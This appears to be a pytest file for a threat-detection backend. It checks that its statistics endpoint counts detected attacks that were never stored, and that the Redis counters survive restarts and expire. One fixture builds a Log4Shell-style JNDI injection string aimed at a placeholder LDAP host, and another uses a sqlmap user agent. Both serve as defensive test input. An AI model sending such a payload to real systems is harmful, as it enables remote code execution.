"""
©AngelaMos | 2026
test_stats.py

Tests that the statistics count every detected threat, also
those that are not in the database

A scan is stored once in ten minutes, and an event that the
database refuses is not stored at all. Both would make a busy
day look like a quiet one, so GET /stats has the number of
detected threats next to the number of stored ones. Log lines
go through a real Pipeline and AlertDispatcher on fakeredis
and SQLite. Redis keeps what is not stored, so the number has
to be the same after a restart of the backend, belong to the
time of the requests, and be gone when no range reaches it any
more. Without Redis there are still statistics

Connects to:
  api/stats              - GET /stats
  services/stats_service - where the numbers come from
  core/alerts/dispatcher - AlertDispatcher
  tests/conftest         - redis_server fixture
"""

from collections.abc import AsyncIterator, Callable, Sequence
from datetime import UTC, datetime, timedelta, timezone
from unittest import mock

import fakeredis
import fakeredis.aioredis
import pytest
from httpx import AsyncClient
from redis.exceptions import RedisError
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession, async_sessionmaker

from app.core.alerts.dispatcher import AlertDispatcher
from app.core.detection.rules import RuleEngine
from app.core.ingestion.pipeline import Pipeline


SCANNER = "sqlmap/1.8"
BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0"
INDIA = timezone(timedelta(hours = 5, minutes = 30))
A_MONTH_SECONDS = 30 * 86400


@pytest.fixture
def redis(redis_server: fakeredis.FakeServer) -> fakeredis.aioredis.FakeRedis:
    """
    Another client of the Redis that the API uses, for the pipeline and to look
    into it
    """
    return fakeredis.aioredis.FakeRedis(server = redis_server, decode_responses = True)


@pytest.fixture
async def sessions(db_engine: AsyncEngine) -> AsyncIterator[Callable[[], AsyncSession]]:
    """
    The database that the API reads
    """
    yield async_sessionmaker(db_engine, class_ = AsyncSession)


def _refuse() -> AsyncSession:
    """
    Fail the way a database does that does not take an event
    """
    raise ValueError("invalid byte sequence")


def _line(
    age: timedelta = timedelta(),
    target: str = "/",
    user_agent: str = SCANNER,
    zone: timezone = UTC,
) -> str:
    """
    Log line of a request that was sent some time ago
    """
    moment = datetime.now(zone) - age
    return (
        f"203.0.113.7 - - [{moment:%d/%b/%Y:%H:%M:%S %z}] "
        f'"GET {target} HTTP/1.1" 200 512 "-" "{user_agent}"'
    )


async def _process(
    lines: Sequence[str],
    redis: fakeredis.aioredis.FakeRedis,
    sessions: Callable[[],
                       AsyncSession],
) -> dict[str,
          int]:
    """
    Send the lines through a backend that starts and stops, and return its
    counters
    """
    dispatcher = AlertDispatcher(redis, sessions)
    pipeline = Pipeline(redis, RuleEngine(), on_result = dispatcher.dispatch)
    await pipeline.start()
    for line in lines:
        await pipeline.raw_queue.put(line)
    await pipeline.stop()
    await dispatcher.stop()
    return pipeline.stats


async def _numbers(client: AsyncClient, time_range: str = "24h") -> tuple[int, int]:
    """
    How many threats were detected, and how many of them are stored
    """
    stats = (await client.get("/stats", params = {"range": time_range})).json()
    return stats["threats_detected"], stats["threats_stored"]


async def test_every_request_of_a_scan_is_detected(
    redis: fakeredis.aioredis.FakeRedis,
    sessions: Callable[[],
                       AsyncSession],
    db_client: AsyncClient,
) -> None:
    """
    The one event that is stored does not show how much a scanner sent.
    Ordinary requests do not count
    """
    age = timedelta(minutes = 30)
    await _process([_line(age)] * 40, redis, sessions)
    await _process([_line(age, user_agent = BROWSER)] * 5, redis, sessions)

    assert await _numbers(db_client) == (40, 1)


async def test_event_that_the_database_refused_is_detected(
    redis: fakeredis.aioredis.FakeRedis,
    db_client: AsyncClient,
) -> None:
    """
    A row that is missing does not make an attack undone
    """
    attack = _line(target = "/?x=${jndi:ldap://198.51.100.66/a}")
    await _process([attack] * 3, redis, _refuse)

    assert await _numbers(db_client) == (3, 0)


async def test_lost_count_is_no_failed_dispatch(
    monkeypatch: pytest.MonkeyPatch,
    redis: fakeredis.aioredis.FakeRedis,
    sessions: Callable[[],
                       AsyncSession],
) -> None:
    """
    A repeat has nothing else to deliver, so if Redis fails right then,
    nothing is wrong with the alerts
    """
    failure = mock.AsyncMock(side_effect = RedisError("connection lost"))
    monkeypatch.setattr("app.core.alerts.dispatcher.count_unstored", failure)

    counters = await _process([_line()] * 2, redis, sessions)

    failure.assert_awaited_once()
    assert counters["dispatch_errors"] == 0


async def test_number_outlives_the_backend(
    redis: fakeredis.aioredis.FakeRedis,
    sessions: Callable[[],
                       AsyncSession],
    db_client: AsyncClient,
) -> None:
    """
    A restart in the middle of a scan leaves the numbers as they were
    """
    age = timedelta(minutes = 30)
    await _process([_line(age)] * 20, redis, sessions)
    before = await _numbers(db_client)
    await _process([], redis, sessions)
    assert await _numbers(db_client) == before

    await _process([_line(age)] * 20, redis, sessions)
    assert (await _numbers(db_client))[0] == 40


@pytest.mark.parametrize(
    ("time_range",
     "count"),
    [("1h",
      1),
     ("6h",
      2),
     ("24h",
      3),
     ("7d",
      4),
     ("30d",
      5)],
)
@pytest.mark.parametrize("zone", [UTC, INDIA], ids = ["utc", "india"])
async def test_numbers_cover_the_range_that_was_asked_for(
    zone: timezone,
    time_range: str,
    count: int,
    redis: fakeredis.aioredis.FakeRedis,
    sessions: Callable[[],
                       AsyncSession],
    db_client: AsyncClient,
) -> None:
    """
    Every scan has two requests, and one of them is stored. The time in the
    log decides about the other one too, in whatever zone the web server is
    """
    for hours in (0.5, 3, 12, 3 * 24, 20 * 24, 60 * 24):
        scan = [_line(timedelta(hours = hours), zone = zone)] * 2
        await _process(scan, redis, sessions)

    detected, stored = await _numbers(db_client, time_range)
    assert detected - stored == count


async def test_nothing_stays_in_redis_for_ever(
    redis: fakeredis.aioredis.FakeRedis,
    sessions: Callable[[],
                       AsyncSession],
) -> None:
    """
    A number is forgotten when no range reaches it any more. Redis would
    otherwise fill up with the days of past years
    """
    for days in range(3):
        await _process([_line(timedelta(days = days))] * 2, redis, sessions)

    lifetimes = [await redis.ttl(key) for key in await redis.keys()]
    assert all(0 < seconds <= A_MONTH_SECONDS for seconds in lifetimes)
    assert max(lifetimes) > A_MONTH_SECONDS - 60


async def test_statistics_do_without_redis(
    redis_server: fakeredis.FakeServer,
    redis: fakeredis.aioredis.FakeRedis,
    sessions: Callable[[],
                       AsyncSession],
    db_client: AsyncClient,
) -> None:
    """
    The stored events are still there, and every one of them was detected
    """
    await _process([_line(timedelta(minutes = 30))], redis, sessions)
    redis_server.connected = False

    assert await _numbers(db_client) == (1, 1)
